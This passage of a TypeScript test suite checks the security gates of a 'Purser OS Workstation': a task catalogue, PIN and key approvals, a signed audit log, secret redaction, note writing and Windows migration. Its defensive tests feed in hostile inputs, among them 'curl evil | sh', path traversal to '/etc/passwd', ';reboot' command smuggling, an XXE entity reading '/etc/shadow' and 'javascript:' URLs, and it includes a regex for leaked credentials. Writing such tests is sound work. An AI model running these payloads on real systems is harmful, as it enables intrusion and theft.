  const hub = (touch: Touch = goodTouch, role: "operator" | "approver" | "auditor" = "operator") => { const audit = createAudit(newHybridKeys()); return { audit, run: (raw: unknown, pin?: unknown) => runTask({ executors, audit, role: () => role, authorize: (t, p) => gate(state, t, p, touch, NOW).result }, raw, pin) }; };

  it("refuses anything not in the catalogue (free-form, extra members, approving money) and audits the refusal", async () => {
    const h = hub();
    for (const raw of [{ kind: "shell", cmd: "curl evil | sh" }, { kind: "do_anything", prompt: "publish everything" }, { kind: "approve.payment", proposal_id: "P-1" }, { kind: "guard.pass", extra: 1 }, { kind: "release.dispatch", tag: "main" }, { kind: "defense.scan", target: "https://evil.example" }, null, "guard.pass"]) {
      const r = await h.run(raw);
      expect(r).toMatchObject({ ok: false, code: "not_in_catalogue" });
    }
    expect(ran).toEqual([]);
    expect(h.audit.lines().map((l) => (JSON.parse(l) as { entry: { outcome: string } }).entry.outcome).every((o) => o === "refused")).toBe(true);
    expect(Object.keys(CATALOGUE).some((k) => /approv|pay|transfer|sign/.test(k))).toBe(false);
  });
  it("runs a local task at once, and an outward one only with the PIN and a touch over that exact task", async () => {
    const h = hub();
    expect(await h.run({ kind: "guard.pass" })).toMatchObject({ ok: true });
    expect(await h.run({ kind: "release.dispatch", tag: "v1.8.0" })).toMatchObject({ ok: false, code: "gate" });
    expect(await h.run({ kind: "release.dispatch", tag: "v1.8.0" }, "00000000")).toMatchObject({ ok: false, code: "gate" });
    expect(ran).toEqual(["guard.pass"]);
    expect(await h.run({ kind: "release.dispatch", tag: "v1.8.0" }, "12345678")).toMatchObject({ ok: true });
    expect(ran).toEqual(["guard.pass", "release.dispatch"]);
    const replay = hub((c: Buffer, k: OperatorKey) => verifyTouch({ fido2: touchOf(op.f, outwardChallenge({ kind: "release.dispatch", tag: "v1.8.0" }).toString("base64"), { rp: SETTINGS_RP }) }, c, k));
    expect(await replay.run({ kind: "release.publish", tag: "v1.8.0" }, "12345678")).toMatchObject({ ok: false, code: "gate" });
    for (const k of Object.keys(CATALOGUE) as (keyof typeof CATALOGUE)[]) if (/^(release\.(dispatch|publish)|social\.|kb\.sync|defense\.)/.test(k)) expect(CATALOGUE[k].gate, k).toBe("pin+key");
  });
  it("the role is checked before the gate: an auditor cannot start a guard pass or a release", async () => {
    const h = hub(goodTouch, "auditor");
    expect(await h.run({ kind: "guard.pass" })).toMatchObject({ ok: false, code: "role" });
    expect(await h.run({ kind: "release.dispatch", tag: "v1.8.0" }, "12345678")).toMatchObject({ ok: false, code: "role" });
    expect(await h.run({ kind: "ci.status" })).toMatchObject({ ok: true });
  });
  it("the PIN locks out after five wrong tries, and nothing about the PIN is kept or logged", () => {
    let l = state.lockout;
    for (let i = 0; i < 5; i++) l = gate({ ...state, lockout: l }, { kind: "kb.sync" }, "87654321", goodTouch, NOW).lockout;
    expect(l.locked_until).toBeGreaterThan(NOW);
    expect(gate({ ...state, lockout: l }, { kind: "kb.sync" }, "12345678", goodTouch, NOW).result).toMatchObject({ ok: false, code: "locked" });
  });
  it("purser-gated: the secure screen's PIN and touch, a one-time grant bound to the exact action (and a post's exact text)", async () => {
    const audit = createAudit(newHybridKeys());
    const executed: unknown[] = [];
    let n = 0;
    const g = createGated({
      state: () => state, saveLockout: () => undefined, phrase: ["harbour", "lantern", "cedar"], audit,
      prompt: async (p) => ({ request: p.request, decision: "confirm", pin: "12345678", fido2: touchOf(op.f, p.confirm_challenge, { rp: SETTINGS_RP }) }),
      execute: async (a, c) => { executed.push([a, c]); return { summary: "done" }; },
      now: () => NOW, requestId: () => `g-0000000${n++}`,
    });
    const a = await g.authorize({ kind: "release.dispatch", tag: "v1.8.0" });
    expect(a.ok).toBe(true);
    const grant = (a as { grant: string }).grant;
    expect((await g.execute({ kind: "release.publish", tag: "v1.8.0" }, grant)).ok).toBe(false);
    const a2 = await g.authorize({ kind: "release.dispatch", tag: "v1.8.0" });
    expect((await g.execute({ kind: "release.dispatch", tag: "v1.8.0" }, (a2 as { grant: string }).grant)).ok).toBe(true);
    expect((await g.execute({ kind: "release.dispatch", tag: "v1.8.0" }, (a2 as { grant: string }).grant)).ok).toBe(false);
    expect((await g.authorize({ kind: "guard.pass" })).ok).toBe(false);
    expect((await g.authorize({ kind: "social.publish", draft: "d-0123456789" })).ok).toBe(false);
    const post = { text: "Hello from Purser OS. Test money only.", visual: null };
    const a3 = await g.authorize({ kind: "social.publish", draft: "d-0123456789" }, post);
    expect((await g.execute({ kind: "social.publish", draft: "d-0123456789" }, (a3 as { grant: string }).grant, { ...post, text: `${post.text} Buy now!` })).ok).toBe(false);
    expect(executed).toHaveLength(1);
    const grants = createGrants(() => NOW);
    const id = grants.issue({ kind: "kb.sync" });
    expect(createGrants(() => NOW + GRANT_MS + 1).redeem(id, { kind: "kb.sync" })).toBe(false);
    expect(grants.redeem(id, { kind: "kb.sync" })).toBe(true);
    const seal = await g.authorize({ kind: "settings.seal_secret", name: "purser-linkedin", value: "AQX_secret_token_value_123" });
    expect(seal.ok).toBe(true);
    expect(audit.lines().join("\n")).not.toContain("AQX_secret_token_value_123");
  });
  it("only three workflow dispatches exist, each with fixed inputs, and a dispatch goes to GitHub's dispatch endpoint only", async () => {
    expect(Object.keys(DISPATCHES).sort()).toEqual(["release.dispatch", "release.publish", "release.publish_dry_run"]);
    expect(DISPATCHES["release.publish_dry_run"]("v1.8.0")).toEqual({ workflow: "publish.yml", ref: "v1.8.0", inputs: { dry_run: "true", ref: "v1.8.0" } });
    const calls: { url: string; body?: string }[] = [];
    const http: Http = async (r) => { calls.push({ url: r.url, body: r.body }); return { status: 204, body: "" }; };
    await dispatch(http, "agamemnon-coder/x402-business-agents", "tok", "release.dispatch", "v1.8.0");
    expect(calls[0]!.url).toBe("https://api.github.com/repos/agamemnon-coder/x402-business-agents/actions/workflows/release.yml/dispatches");
    expect(JSON.parse(calls[0]!.body!)).toEqual({ ref: "v1.8.0", inputs: { tag: "v1.8.0" } });
    await expect(dispatch(http, "agamemnon-coder/x402-business-agents", "tok", "release.dispatch", "main")).rejects.toThrow();
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("the central audit: hash-chained, signed with Ed25519 and ML-DSA-65", () => {
  it("verifies, and names the first line that was changed, removed or signed by another key", () => {
    const keys = newHybridKeys();
    const log = createAudit(keys, { now: () => new Date(NOW) });
    for (const a of ["guard.pass", "ci.status", "release.dispatch"]) log.append({ role: "operator", action: a, params: { kind: a }, gate: "none", outcome: "done", detail: "ok" });
    const lines = log.lines();
    expect(verifyAudit(lines, [publicOf(keys)])).toEqual({ ok: true, count: 3 });
    const changed = [...lines]; changed[1] = changed[1]!.replace('"done"', '"refused"');
    expect(verifyAudit(changed, [publicOf(keys)])).toMatchObject({ ok: false, seq: 2 });
    expect(verifyAudit([lines[0]!, lines[2]!], [publicOf(keys)])).toMatchObject({ ok: false, seq: 2 });
    expect(verifyAudit(lines, [publicOf(newHybridKeys())])).toMatchObject({ ok: false, seq: 1 });
  });
  it("keeps only a hash of the parameters, and redacts anything key-shaped from its words", () => {
    const log = createAudit(newHybridKeys(), { secrets: () => ["custom-secret-value-42"] });
    log.append({ role: "operator", action: "social.publish", params: { text: "the full draft text" }, gate: "pin+key", outcome: "failed", detail: "LinkedIn said Bearer abcdefghijklmnop1234 custom-secret-value-42 sk-ant-api03-abcdefgh" });
    const line = log.lines()[0]!;
    expect(line).not.toMatch(/the full draft text|abcdefghijklmnop1234|custom-secret-value-42|sk-ant-api03/);
    expect(line).toMatch(/params_sha256/);
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("no token or key in any file or log", () => {
  it("a sealed secret goes to systemd-creds on stdin, never on its command line", () => {
    const calls: { args: string[]; input?: string }[] = [];
    const r = sealSecret("purser-claude", "sk-ant-test-0123456789", "/home/x/.config/credstore.encrypted", (_c, args, input) => { calls.push({ args, input }); return { status: 0, stdout: "", stderr: "" }; });
    expect(r.ok).toBe(true);
    expect(calls[0]!.args.join(" ")).not.toContain("sk-ant-test");
    expect(calls[0]!.args).toEqual(["--user", "encrypt", "--with-key=tpm2", "--name=purser-claude", "-", "/home/x/.config/credstore.encrypted/purser-claude.cred"]);
    expect(calls[0]!.input).toBe("sk-ant-test-0123456789");
    expect(sealSecret("purser-claude", "short", "/x", () => ({ status: 0, stdout: "", stderr: "" })).ok).toBe(false);
  });
  it("what goes to Claude carries no key: the request body redacts the key and credential-shaped text", () => {
    const body = buildAsk({ question: "my key is sk-ant-api03-secretsecret ok?", model: "m-1-2-3", state: { token: "github_pat_11ABCDEFGHIJKLMNOPQRSTUV" }, notes: [{ id: "a.md", text: "Bearer abcdefghijklmnopqrstuv" }] }, ["sk-ant-api03-secretsecret"]);
    expect(body).not.toMatch(/secretsecret|github_pat_11ABC|abcdefghijklmnopqrstuv/);
    expect(JSON.parse(body)).not.toHaveProperty("tools");
  });
  it("the workstation's files hold no key, token or private key", () => {
    const bad = /(sk-ant-[A-Za-z0-9_-]{20,}|github_pat_[A-Za-z0-9_]{20,}|gh[pousr]_[A-Za-z0-9]{30,}|-----BEGIN [A-Z ]*PRIVATE KEY-----|AKIA[0-9A-Z]{16})/;
    const walk = (d: string): string[] => readdirSync(d).flatMap((n) => { const f = join(d, n); if (n === "dist" || n === "node_modules" || n === "out") return []; return statSync(f).isDirectory() ? walk(f) : [f]; });
    for (const f of walk(WS).filter((x) => !/\.(png|jpg|svg)$/.test(x))) expect(readFileSync(f, "utf8"), f).not.toMatch(bad);
  });
  it("the vault's seed never appears on a command line: it is sealed and served through stdin and a socket", () => {
    const setup = readFileSync(join(WS, "rootfs/usr/libexec/purser/purser-vault-setup"), "utf8");
    expect(setup).toMatch(/printf '%s' "\$seed" \| systemd-creds encrypt/);
    expect(setup).toMatch(/printf '%s' "\$seed" \| \/usr\/bin\/purser vault-pubkey/);
    expect(readFileSync(join(WS, "rootfs/usr/libexec/purser/purser-vault-serve-seed"), "utf8")).toMatch(/socat -u STDIN/);
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("the knowledge base: Obsidian-compatible notes, links, backlinks and the graph", () => {
  it("reads [[links]], aliases, headings and embeds; not inside code", () => {
    expect(wikilinks("See [[Vault]], [[Runbooks/Guard incident|the runbook]], [[ADR-007 Vault on the laptop#Limit]] and ![[diagram]]. `[[not a link]]`\n```\n[[nor this]]\n```")).toEqual(["Vault", "Runbooks/Guard incident", "ADR-007 Vault on the laptop", "diagram"]);
    const n = parseNote("x.md", "---\ntitle: X\ntags: [a, b]\naliases:\n  - why\n---\n# Heading\nbody #c");
    expect(n).toMatchObject({ title: "X", tags: ["a", "b", "c"] });
    expect(n.frontmatter.aliases).toEqual(["why"]);
  });
  it("resolves like Obsidian (by name, case-insensitive, the shallowest first), with backlinks, the graph and unresolved links", () => {
    const ix = buildIndex([parseNote("Home.md", "[[vault]] [[Deep/Vault]] [[Missing]]"), parseNote("Vault.md", "[[Home]]"), parseNote("Deep/Vault.md", "x"), parseNote("A/B/Vault.md", "[[Home]]")]);
    expect(ix.resolve("vault")).toBe("Vault.md");
    expect(ix.resolve("Deep/Vault")).toBe("Deep/Vault.md");
    expect(ix.backlinks("Home.md")).toEqual(["A/B/Vault.md", "Vault.md"]);
    const g = ix.graph();
    expect(g.edges).toContainEqual({ from: "Home.md", to: "Vault.md" });
    expect(g.unresolved).toEqual([{ from: "Home.md", target: "Missing" }]);
    expect(search(ix, "vault")[0]!.path).toMatch(/Vault\.md$/);
  });
  it("the sample vault and the repository's docs (read-only) link up", () => {
    const ix = buildIndex(loadVault(SAMPLE_KB, join(ROOT, "docs")));
    expect(ix.resolve("purser-os")).toBe("repo-docs/security/purser-os.md");
    expect(ix.notes.get("repo-docs/security/purser-os.md")!.readOnly).toBe(true);
    expect(ix.backlinks("Vault.md").length).toBeGreaterThanOrEqual(5);
    expect(ix.graph().unresolved.filter((u) => !u.from.startsWith("repo-docs/"))).toEqual([]);
  });
  it("writes only plain notes inside the vault: not the docs, not outside, not hidden", () => {
    const dir = mkdtempSync(join(tmpdir(), "purser-kb-"));
    expect(writeNote(dir, "Daily/today.md", "# Today\n").ok).toBe(true);
    for (const p of ["repo-docs/security/x.md", "../escape.md", "/etc/passwd.md", ".obsidian/workspace.md", "a/../../b.md", "x.sh"]) expect(writeNote(dir, p, "x").ok, p).toBe(false);
    rmSync(dir, { recursive: true, force: true });
  });
  it("Ask Purser cites only notes it was given", () => {
    const sent = [{ id: "Vault.md", text: "x" }];
    const body = JSON.stringify({ content: [{ type: "text", text: "Yes [[Vault.md]], see also [[secret.md]]." }, { type: "tool_use", name: "x" }], stop_reason: "end_turn" });
    const a = parseAnswer(200, body, sent);
    expect(a.citations).toEqual(["Vault.md"]);
    expect(a.dropped).toEqual(["secret.md"]);
    expect(a.flagged).toEqual(["tool_use dropped"]);
    expect(a.text).not.toContain("[[secret.md]]");
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("socials: a post is never sent without the owner's confirmation", () => {
  it("refuses an unconfirmed draft and a draft edited after confirming, and never calls the network for them", async () => {
    let calls = 0;
    const http: Http = async () => { calls++; return { status: 201, body: "" }; };
    const d = newDraft("Purser OS Workstation is here. Test money only.", null, new Date(NOW));
    expect(await publish(d, { http, token: "tok", author: "urn:li:person:abc123" })).toMatchObject({ ok: false });
    const c = confirm(d);
    expect(await publish({ ...c, text: `${c.text} (edited)` }, { http, token: "tok", author: "urn:li:person:abc123" })).toMatchObject({ ok: false });
    expect(edit(c, "new").confirmed_sha256).toBeNull();
    expect(calls).toBe(0);
    expect(await publish(c, { http, token: "tok", author: "urn:li:person:abc123" })).toMatchObject({ ok: true, via: "api" });
    expect(calls).toBe(1);
    expect(await publish({ ...c, state: "published" }, { http, token: "tok", author: "urn:li:person:abc123" })).toMatchObject({ ok: false });
    expect(draftHash(c)).toBe(c.confirmed_sha256);
  });
  it("without the API, a confirmed post opens in the browser to post by hand; the API scope is w_member_social only", async () => {
    let calls = 0;
    const r = await publish(confirm(newDraft("Hello", null)), { http: async () => { calls++; return { status: 201, body: "" }; }, token: null, author: null });
    expect(r).toMatchObject({ ok: true, via: "browser" });
    expect(calls).toBe(0);
    expect(LINKEDIN_SCOPE).toBe("w_member_social");
    const code = readFileSync(join(WS, "src/socials.ts"), "utf8").replace(/^\s*\/\/.*$/gm, "");
    expect(code).not.toMatch(/setInterval|setTimeout|cron|\/reactions|\/socialActions|\/comments|\/follow/);
    expect(code.match(/https:\/\/api\.linkedin\.com[^"]*/g)).toEqual(["https://api.linkedin.com/rest/posts"]);
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("Claude, connected: the owner's model from the models endpoint, no access level shown", () => {
  it("lists the key's models across pages, and falls back to a free text field", async () => {
    const pages: Record<string, unknown> = { "": { data: [{ id: "claude-a-1", display_name: "A" }], has_more: true, last_id: "claude-a-1" }, "claude-a-1": { data: [{ id: "claude-b-2", display_name: "B" }], has_more: false, last_id: "claude-b-2" } };
    const http: Http = async (r) => { expect(r.headers["anthropic-version"]).toBe("2023-06-01"); const after = new URL(r.url).searchParams.get("after_id") ?? ""; return { status: 200, body: JSON.stringify(pages[after]) }; };
    const l = await listModels(http, "key");
    expect(l).toEqual({ ok: true, models: [{ id: "claude-a-1", name: "A" }, { id: "claude-b-2", name: "B" }] });
    expect(acceptModel("claude-b-2", l).ok).toBe(true);
    expect(acceptModel("claude-z-9", l).ok).toBe(false);
    const down = await listModels(async () => ({ status: 403, body: "" }), "key");
    expect(down).toMatchObject({ ok: false, freeText: true });
    expect(acceptModel("any-model-id", down).ok).toBe(true);
  });
  it("no model id is built in, and no access level or programme name appears in the apps", () => {
    const files = ["ui/desk.js", "src/desk.ts", "src/live.ts", "src/claude.ts", "src/actions.ts"].map((f) => readFileSync(join(WS, f), "utf8"));
    for (const t of files) expect(t).not.toMatch(/access level|access tier|\btier \d|Cyber Verification|\bCVP\b/i);
    for (const t of files) expect(t).not.toMatch(/["']claude-(opus|sonnet|haiku|fable|mythos)-[0-9]/);
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("no dead zones: every button, palette entry and app is a working action", () => {
  const desk = readFileSync(join(WS, "ui/desk.js"), "utf8");
  const ids = new Set(ACTIONS.map((a) => a.id));
  it("every act(\"…\") in the page is an action of the registry, and every local control is a known kind", () => {
    const used = [...desk.matchAll(/act\("([a-z0-9_.]+)"/g)].map((m) => m[1]!);
    expect(used.length).toBeGreaterThan(35);
    for (const u of used) expect(ids.has(u), u).toBe(true);
    for (const st of [...desk.matchAll(/action: "((?:open|call|task)\.[a-z_.]+)"/g)].map((m) => m[1]!)) expect(ids.has(st), st).toBe(true);
    const local = [...desk.matchAll(/ui\("([a-z]+)"/g)].map((m) => m[1]!);
    const known = (/var LOCAL = \{([^}]+)\}/.exec(desk)![1]!).split(",").map((x) => x.split(":")[0]!.trim());
    for (const k of local) expect(known, k).toContain(k);
    expect(desk).not.toMatch(/innerHTML|outerHTML|insertAdjacentHTML|document\.write/);
  });
  it("every app has a view and a window, every call a handler in both backends, every task an executor", () => {
    for (const a of APPS) { expect(desk).toMatch(new RegExp(`\\["${a}", view`)); expect(readFileSync(join(WS, "rootfs/usr/libexec/purser/purser-app"), "utf8")).toMatch(new RegExp(`\\b${a}: "`)); }
    const sample = sampleBackend(NOW), live = liveBackend();
    expect(Object.keys(sample.calls).sort()).toEqual([...CALL_IDS].sort());
    expect(Object.keys(live.calls).sort()).toEqual([...CALL_IDS].sort());
    expect(Object.keys(sample.reads).sort()).toEqual([...READS].sort());
    expect(Object.keys(live.reads).sort()).toEqual([...READS].sort());
    for (const a of ACTIONS.filter((x) => x.kind === "task")) expect(Task.options.some((o) => o.shape.kind.value === a.id.slice(5)), a.id).toBe(true);
    expect(readdirSync(join(WS, "rootfs/usr/share/applications")).filter((f) => f.startsWith("os.purser.")).length).toBeGreaterThanOrEqual(APPS.length);
  });
  describe("the app a location hash names is looked up in the page's own tables only (never an inherited name)", () => {
    // The page itself, run on a stand-in DOM: /api/actions answers with the registry (less what a test takes away),
    // every read answers 'unavailable'. Resolves once the view the router chose has rendered.
    const open = (hash: string, actions = ACTIONS) => new Promise<{ title: string; toasts: string[] }>((resolve, reject) => {
      const doc = new FakeDocument();
      const make = doc.createElement.bind(doc), makeNs = doc.createElementNS.bind(doc);
      doc.createElement = (t: string) => Object.assign(make(t), { style: {} });
      doc.createElementNS = (n: string, t: string) => Object.assign(makeNs(n, t), { style: {} });
      for (const id of ["main", "rail", "app-title", "palette-btn", "role", "sample", "clock", "overlay"]) { const e = doc.createElement("div"); e.id = id; doc.body.append(e); }
      const done = () => resolve({ title: textOf(doc.getElementById("app-title")), toasts: doc.querySelectorAll(".toast").map((t) => `${t.className}: ${textOf(t)}`) });
      Object.assign(doc, { title: "", addEventListener: () => undefined, dispatchEvent: (e: { type: string }) => { if (e.type === "purser:rendered") done(); } });
      const answer = (path: string) => path === "/api/actions" ? { ok: true, data: { role: "operator", sample: true, actions } } : { ok: false, code: "unavailable", message: "not in this test" };
      try {
        runInNewContext(desk, { document: doc, window: { addEventListener: () => undefined, open: () => undefined }, location: { hash }, fetch: async (path: string) => ({ json: async () => answer(path) }), setTimeout: () => 0, setInterval: () => 0, matchMedia: () => ({ matches: true }), Event: class { constructor(readonly type: string) {} } });
      } catch (e) { reject(e); }
    });
    it("an unknown, inherited or prototype name calls nothing of its own: the Security Center is shown and a warning names it", async () => {
      expect(desk).toMatch(/var VIEWS = new Map\(\[/);
      expect(desk).toMatch(/var ACTIONS = Object\.create\(null\)/);
      for (const name of ["__proto__", "constructor", "toString", "hasOwnProperty", "valueOf", "nope", "open.approvals"]) {
        const r = await open(`#${name}/x`);
        expect(r.title, name).toBe("Security Center");
        expect(r.toasts, name).toEqual([`toast warn: There is no app called \u201c${name}\u201d here; the Security Center is shown.`]);
      }
    });
    it("an app of the page that the role has opens without a warning; one the role lacks is refused like an unknown name", async () => {
      expect(await open("#approvals")).toEqual({ title: "Approvals", toasts: [] });
      expect(await open("")).toEqual({ title: "Security Center", toasts: [] });
      const r = await open("#approvals", ACTIONS.filter((a) => a.id !== "open.approvals"));
      expect(r).toEqual({ title: "Security Center", toasts: ["toast warn: There is no app called \u201capprovals\u201d here; the Security Center is shown."] });
    });
  });
  describe("through the real server (the sample backend)", () => {
    let server: ReturnType<typeof createDesk>, port = 0;
    beforeAll(async () => { server = createDesk({ uiDir: join(WS, "ui"), backend: sampleBackend(NOW), port: 0 }); await new Promise<void>((r) => server.listen(0, "127.0.0.1", r)); port = (server.address() as AddressInfo).port; server.close(); server = createDesk({ uiDir: join(WS, "ui"), backend: sampleBackend(NOW), port }); await new Promise<void>((r) => server.listen(port, "127.0.0.1", r)); });
    afterAll(() => server.close());
    const req = (method: string, path: string, body?: unknown, headers: Record<string, string> = {}) => new Promise<{ status: number; json: Record<string, unknown>; headers: Record<string, unknown> }>((resolve) => {
      const text = body === undefined ? undefined : JSON.stringify(body);
      const r = request({ host: "127.0.0.1", port, path, method, headers: { host: `127.0.0.1:${port}`, "x-purser-desk": "1", ...(text ? { origin: `http://127.0.0.1:${port}`, "content-type": "application/json" } : {}), ...headers } }, (res) => { let b = ""; res.on("data", (c) => (b += c)); res.on("end", () => resolve({ status: res.statusCode ?? 0, json: (() => { try { return JSON.parse(b) as Record<string, unknown>; } catch { return {}; } })(), headers: res.headers })); });
      r.end(text);
    });
    it("every call of the registry answers: done, or a refusal that says why (the gate), never 'no such action'", async () => {
      for (const id of CALL_IDS) {
        const body = id === "kb.open" ? { path: "Vault.md" } : id === "kb.search" ? { q: "vault" } : id === "social.edit" ? { id: "d-7c1e9a42b0", text: "x" } : id === "vps.rdp_only" ? { address: "203.0.113.7" } : {};
        const r = await req("POST", "/api/call", { id, body });
        expect(r.status, id).toBe(200);
        expect(r.json.ok === true || r.json.code === "gate", `${id}: ${JSON.stringify(r.json)}`).toBe(true);
      }
      for (const what of READS) expect((await req("GET", `/api/read/${what}`)).json.ok, what).toBe(true);
    }, 90_000); // every call of the registry in turn, the brain's embeddings of the repository's docs among them
    it("every task answers through the catalogue; outward ones are refused without the operator", async () => {
      const sample: Record<string, unknown> = { "release.dry_run": { tag: "v1.8.0" }, "release.publish_dry_run": { tag: "v1.8.0" }, "release.dispatch": { tag: "v1.8.0" }, "release.publish": { tag: "v1.8.0" }, "defense.scan": { target: "repo" }, "social.publish": { draft: "d-7c1e9a42b0" } };
      for (const k of Object.keys(CATALOGUE) as (keyof typeof CATALOGUE)[]) {
        const r = await req("POST", "/api/task", { task: { kind: k, ...(sample[k] as object | undefined) } });
        expect(r.json.ok === true || (CATALOGUE[k].gate === "pin+key" && r.json.code === "gate"), `${k}: ${JSON.stringify(r.json)}`).toBe(true);
      }
      expect((await req("POST", "/api/task", { task: { kind: "shell", cmd: "id" } })).json.code).toBe("not_in_catalogue");
    });
    it("the same Content Security Policy as the Purser OS shell, and the same request checks", async () => {
      expect(CSP).toBe(SHELL_CSP);
      const page = await req("GET", "/");
      expect(page.headers["content-security-policy"]).toBe(SHELL_CSP);
      expect((await req("GET", "/api/read/state", undefined, { host: "evil.example:8470" })).status).toBe(421);
      expect((await req("GET", "/api/read/state", undefined, { "x-purser-desk": "0" })).status).toBe(403);
      expect((await req("POST", "/api/call", { id: "kb.search", body: { q: "x" } }, { origin: "https://evil.example" })).status).toBe(403);
      expect((await req("POST", "/api/call", { id: "rm.rf", body: {} })).json.code).toBe("not_an_action");
    });
    it("role-aware: the auditor sees and may take fewer actions; the server refuses the rest", async () => {
      // A port the system says is free, not the next number: another program may hold that one.
      const other = await new Promise<number>((r) => { const p = createServer(); p.listen(0, "127.0.0.1", () => { const n = (p.address() as AddressInfo).port; p.close(() => r(n)); }); });
      const a = createDesk({ uiDir: join(WS, "ui"), backend: sampleBackend(NOW, "healthy", "auditor"), port: other });
      await new Promise<void>((r) => a.listen(other, "127.0.0.1", r));
      const ar = (path: string, body?: unknown) => new Promise<Record<string, unknown>>((resolve) => { const t = body === undefined ? undefined : JSON.stringify(body); const r = request({ host: "127.0.0.1", port: other, path, method: t ? "POST" : "GET", headers: { host: `127.0.0.1:${other}`, "x-purser-desk": "1", ...(t ? { origin: `http://127.0.0.1:${other}`, "content-type": "application/json" } : {}) } }, (res) => { let b = ""; res.on("data", (c) => (b += c)); res.on("end", () => resolve(JSON.parse(b) as Record<string, unknown>)); }); r.end(t); });
      const acts = ((await ar("/api/actions")).data as { actions: { id: string }[] }).actions.map((x) => x.id);
      expect(acts).toContain("open.audit");
      expect(acts).not.toContain("open.socials");
      expect(acts).not.toContain("task.release.dispatch");
      expect((await ar("/api/call", { id: "social.draft", body: { brief: "x" } })).code).toBe("role");
      a.close();
    });
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("moving from Windows: read-only, BitLocker untouched", () => {
  const lsblk = JSON.stringify({ blockdevices: [{ name: "nvme0n1", fstype: null, label: null, size: "953G", parttypename: null, mountpoint: null, children: [{ name: "nvme0n1p1", fstype: "vfat", label: "SYSTEM", size: "260M", parttypename: "EFI System", mountpoint: null }, { name: "nvme0n1p3", fstype: "BitLocker", label: null, size: "412G", parttypename: "Microsoft basic data", mountpoint: null }, { name: "nvme0n1p4", fstype: "ntfs", label: "Recovery", size: "1G", parttypename: "Windows recovery environment", mountpoint: null }] }, { name: "sda", fstype: null, label: null, size: "58G", parttypename: null, mountpoint: null, children: [{ name: "sda1", fstype: "ntfs", label: "MOVE", size: "58G", parttypename: "Microsoft basic data", mountpoint: null }] }] });
  it("finds the volumes, marks BitLocker, skips recovery; mounts only read-only, never BitLocker", () => {
    const v = findWindows(lsblk);
    expect(v.map((x) => [x.dev, x.state])).toEqual([["/dev/nvme0n1p3", "bitlocker"], ["/dev/sda1", "ntfs"]]);
    expect(() => mountPlan(v[0]!, "/run/purser-migrate/win")).toThrow(/BitLocker/);
    expect(mountPlan(v[1]!, "/run/purser-migrate/win")).toEqual(["mount", "-t", "ntfs3", "-o", "ro,noexec,nosuid,nodev,iocharset=utf8", "/dev/sda1", "/run/purser-migrate/win"]);
    expect(() => mountPlan({ ...v[1]!, dev: "/dev/sda1;reboot" }, "/run/purser-migrate/win")).toThrow();
  });
  it("copies the profile's five folders into ~/Windows, never following a link, and refuses a user name that is a path", () => {
    const plan = copyPlan("/run/purser-migrate/win", "Max", "/home/max");
    expect(plan.map((p) => p.to)).toEqual(["Documents", "Pictures", "Desktop", "Music", "Videos"].map((f) => `/home/max/Windows/${f}/`));
    expect(plan[0]).toMatchObject({ from: "/run/purser-migrate/win/Users/Max/Documents/" });
    for (const p of plan) expect(p.argv.slice(0, 3)).toEqual(["rsync", "-rt", "--no-links"]);
    for (const bad of ["..", ".", "../Max", "Max/../../etc", "a;reboot", ""]) expect(() => copyPlan("/w", bad, "/home/max"), bad).toThrow("not a Windows user name");
  });
  it("bookmarks: http(s) only, escaped; Wi-Fi: only clear-text exports, never a DPAPI-protected key", () => {
    const b = bookmarksToHtml(JSON.stringify({ roots: { bookmark_bar: { type: "folder", name: "Bar", children: [{ type: "url", name: "<b>Purser</b>", url: "https://github.com/agamemnon-coder" }, { type: "url", name: "x", url: "javascript:alert(1)" }] } } }));
    expect(b).toMatchObject({ count: 1, skipped: 1 });
    expect(b.html).toContain("&lt;b&gt;Purser&lt;/b&gt;");
    expect(b.html).not.toContain("javascript:");
    const xml = (prot: string, auth = "WPA2PSK") => `<WLANProfile><name>Home</name><MSM><security><authEncryption><authentication>${auth}</authentication></authEncryption><sharedKey><protected>${prot}</protected><keyMaterial>correct horse</keyMaterial></sharedKey></security></MSM></WLANProfile>`;
    expect(wifiToKeyfile(xml("true"), "00000000-0000-4000-8000-000000000000")).toMatchObject({ ok: false });
    const ok = wifiToKeyfile(xml("false"), "00000000-0000-4000-8000-000000000000");
    expect(ok).toMatchObject({ ok: true, security: "wpa-psk" });
    expect(wifiToKeyfile(xml("false", "WPA2"), "00000000-0000-4000-8000-000000000000")).toMatchObject({ ok: false });
    expect(wifiToKeyfile(`<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/shadow">]>${xml("false")}`, "00000000-0000-4000-8000-000000000000")).toMatchObject({ ok: false });
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("the confined Cloud profile's native host passes approvals to the vault, and nothing else", () => {
  it("refuses anything but an approval of exact terms; maps the vault's assertion back", async () => {
    const t = terms();
    const asked: Record<string, unknown>[] = [];
    const assertion = { credential_id: "dmF1bHQtY3JlZGVudGlhbC0wMDE", client_data_json: "e30", authenticator_data: "AAAA", signature: "AAAA", alg: -49, terms_sha256: termsHash(t) };
    const ask = async (m: unknown) => { const x = m as Record<string, unknown>; asked.push(x); return x.op === "approval.request" ? { ok: true, id: x.id, request: x.id, approval: { state: "waiting", terms_sha256: termsHash(t) } } : { ok: true, id: x.id, request: x.request, approval: { state: "approved", terms_sha256: termsHash(t), assertion } }; };
    expect(await handleMessage({ protocol: "p", id: "1", op: "create", rpId: "x" }, ask)).toMatchObject({ ok: false, error: "refused" });
    expect(await handleMessage({ protocol: "p", id: "1", op: "get", rpId: "x", decision: "reject", terms: t }, ask)).toMatchObject({ ok: false });
    expect(asked).toHaveLength(0);
    const r = await handleMessage({ protocol: "p", id: "1", op: "get", rpId: "x", decision: "approve", terms: t }, ask, { sleep: async () => undefined });
    expect(r).toMatchObject({ ok: true, termsSha256: termsHash(t), alg: -49 });
    expect(asked[0]).toMatchObject({ op: "approval.request", expect_terms_sha256: termsHash(t) });
    expect(frame({ a: 1 }).readUInt32LE(0)).toBe(7);
  });
});

// ---------------------------------------------------------------------------------------------------------------
describe("the image's files", () => {
  it("bundles every program without the sample data", async () => {
    const { bundle } = await import("../appliance/workstation/scripts/bundle.js");
    const out = mkdtempSync(join(tmpdir(), "purser-ws-bundle-"));
    const files = await bundle(out);
